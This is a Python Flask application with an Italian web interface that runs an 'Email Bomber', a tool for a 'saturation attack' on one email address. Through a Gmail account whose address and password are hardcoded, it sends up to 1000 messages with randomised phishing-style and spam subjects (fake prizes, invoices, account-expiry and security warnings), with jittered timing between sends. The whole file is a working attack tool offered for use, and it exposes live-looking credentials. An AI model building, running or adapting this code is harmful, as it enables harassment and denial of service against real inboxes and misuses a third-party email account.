from flask import Flask, request, jsonify
import smtplib
import time
import threading
import random
import os

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'lepxfpermxmjhlfg'

stats = {}

SPAM_MESSAGES = [
    ("Offerta esclusiva!", "Hai vinto un premio fantastico! Clicca qui per ritirarlo"),
    ("La tua fattura", "In allegato la fattura n. " + str(random.randint(1000,9999))),
    ("Conferma ordine", "Il tuo ordine #ORD-" + str(random.randint(100,999)) + " e stato confermato"),
    ("Account in scadenza", "Il tuo account scade tra 24 ore! Rinnova ora"),
    ("Nuovo messaggio", "Hai ricevuto un nuovo messaggio vocale"),
    ("Promo Amazon", "Sconto 50% solo oggi! Offerta limitata"),
    ("Newsletter", "Iscriviti alla nostra newsletter settimanale"),
    ("Notifica sicurezza", "Qualcuno ha accesso dal tuo dispositivo"),
    ("Bonus disponibile", "Hai un bonus di 50 euro da utilizzare"),
    ("Aggiornamento", "E disponibile un nuovo aggiornamento per il tuo dispositivo"),
    ("Concorso", "Partecipa al concorso e vinci un iPhone gratis!"),
    ("Reminder", "Ti ricordiamo il appuntamento di domani alle 15:00"),
    ("Survey", "Rispondi al questionario e ricevi uno sconto"),
    ("Notifica", "Il tuo file e pronto per il download"),
    ("Speciale", "Solo per te: offerta imperdibile con codice SPY" + str(random.randint(100,999)))
]

def send_email(to_email, subject, body):
    try:
        msg = f"From: {MY_EMAIL}\nTo: {to_email}\nSubject: {subject}\n\n{body}"
        with smtplib.SMTP_SSL('smtp.gmail.com', 465) as server:
            server.login(MY_EMAIL, MY_PASSWORD)
            server.sendmail(MY_EMAIL, to_email, msg)
        return True
    except Exception as e:
        return False

def bomber(target, count, interval):
    sid = str(int(time.time()))
    stats[sid] = {"sent": 0, "total": count, "done": False}
    for i in range(count):
        subject, body = random.choice(SPAM_MESSAGES)
        ok = send_email(target, subject, body)
        if ok:
            stats[sid]["sent"] += 1
        time.sleep(interval + random.uniform(0, 0.5))
    stats[sid]["done"] = True

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0a0a0a;color:#fff;min-height:100vh;padding:20px}
.header{text-align:center;padding:30px 0}
.header h1{font-size:28px;color:#ff4444}
.header p{color:#666;margin-top:8px}
.card{background:#1a1a1a;border-radius:16px;padding:24px;margin:20px auto;max-width:400px;border:1px solid #333}
label{display:block;font-size:13px;color:#888;margin-bottom:8px}
input,select{width:100%;padding:14px;background:#0a0a0a;border:1px solid #333;border-radius:10px;color:#fff;font-size:16px;margin-bottom:16px}
input:focus{border-color:#ff4444;outline:none}
.btn{width:100%;padding:16px;background:linear-gradient(135deg,#ff4444,#ff8800);border:none;border-radius:12px;color:#fff;font-size:18px;font-weight:bold;cursor:pointer}
.btn:disabled{opacity:0.5}
.progress{margin-top:20px;display:none}
.progress.show{display:block}
.bar{width:100%;height:8px;background:#333;border-radius:4px;overflow:hidden}
.fill{height:100%;background:linear-gradient(135deg,#ff4444,#ff8800);transition:width 0.3s;width:0%}
.stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin-top:15px}
.stat{background:#0a0a0a;border-radius:10px;padding:12px;text-align:center}
.stat .num{font-size:24px;font-weight:bold;color:#ff4444}
.stat .lbl{font-size:11px;color:#666;margin-top:4px}
.status{margin-top:15px;text-align:center;font-size:14px;color:#666}
</style>
</head>
<body>
<div class="header">
<h1>Email Bomber</h1>
<p>Saturation attack</p>
</div>
<div class="card">
<label>Email destinatario</label>
<input type="email" id="email" placeholder="target@gmail.com">
<label>Quantita email</label>
<select id="count">
<option value="50">50</option>
<option value="100" selected>100</option>
<option value="500">500</option>
<option value="1000">1000</option>
</select>
<label>Intervallo</label>
<select id="interval">
<option value="1" selected>1 secondo (veloce)</option>
<option value="3">3 secondi</option>
<option value="5">5 secondi</option>
</select>
<button class="btn" id="btn" onclick="start()">BOMBARDA</button>
<div class="progress" id="prog">
<div class="bar"><div class="fill" id="fill"></div></div>
<div class="stats">
<div class="stat"><div class="num" id="sent">0</div><div class="lbl">Inviate</div></div>
<div class="stat"><div class="num" id="total">0</div><div class="lbl">Totali</div></div>
<div class="stat"><div class="num" id="pct">0%</div><div class="lbl">%</div></div>
</div>
<div class="status" id="status"></div>
</div>
</div>
<script>
function start(){
var email=document.getElementById('email').value;
if(!email){alert('Inserisci email');return}
var count=parseInt(document.getElementById('count').value);
var interval=parseFloat(document.getElementById('interval').value);
document.getElementById('btn').disabled=true;
document.getElementById('prog').classList.add('show');
document.getElementById('status').textContent='Bombardamento in corso...';
fetch('/bomb',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:email,count:count,interval:interval})})
.then(function(r){return r.json()})
.then(function(d){track(d.id,count)});
}
function track(id,total){
fetch('/status?id='+id)
.then(function(r){return r.json()})
.then(function(d){
document.getElementById('sent').textContent=d.sent;
document.getElementById('total').textContent=total;
var pct=Math.round((d.sent/total)*100);
document.getElementById('pct').textContent=pct+'%';
document.getElementById('fill').style.width=pct+'%';
if(d.done){
document.getElementById('status').textContent='Completato!';
document.getElementById('btn').disabled=false;
}else{
setTimeout(function(){track(id,total)},2000);
}
});
}
</script>
</body>
</html>'''

@app.route('/bomb', methods=['POST'])
def bomb():
    d = request.json
    email = d.get('email', '')
    count = int(d.get('count', 100))
    interval = float(d.get('interval', 1))
    sid = str(int(time.time()))
    t = threading.Thread(target=bomber, args=(email, count, interval))
    t.daemon = True
    t.start()
    return jsonify({'id': sid})

@app.route('/status')
def status():
    sid = request.args.get('id', '')
    s = stats.get(sid, {'sent': 0, 'total': 0, 'done': False})
    return jsonify(s)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)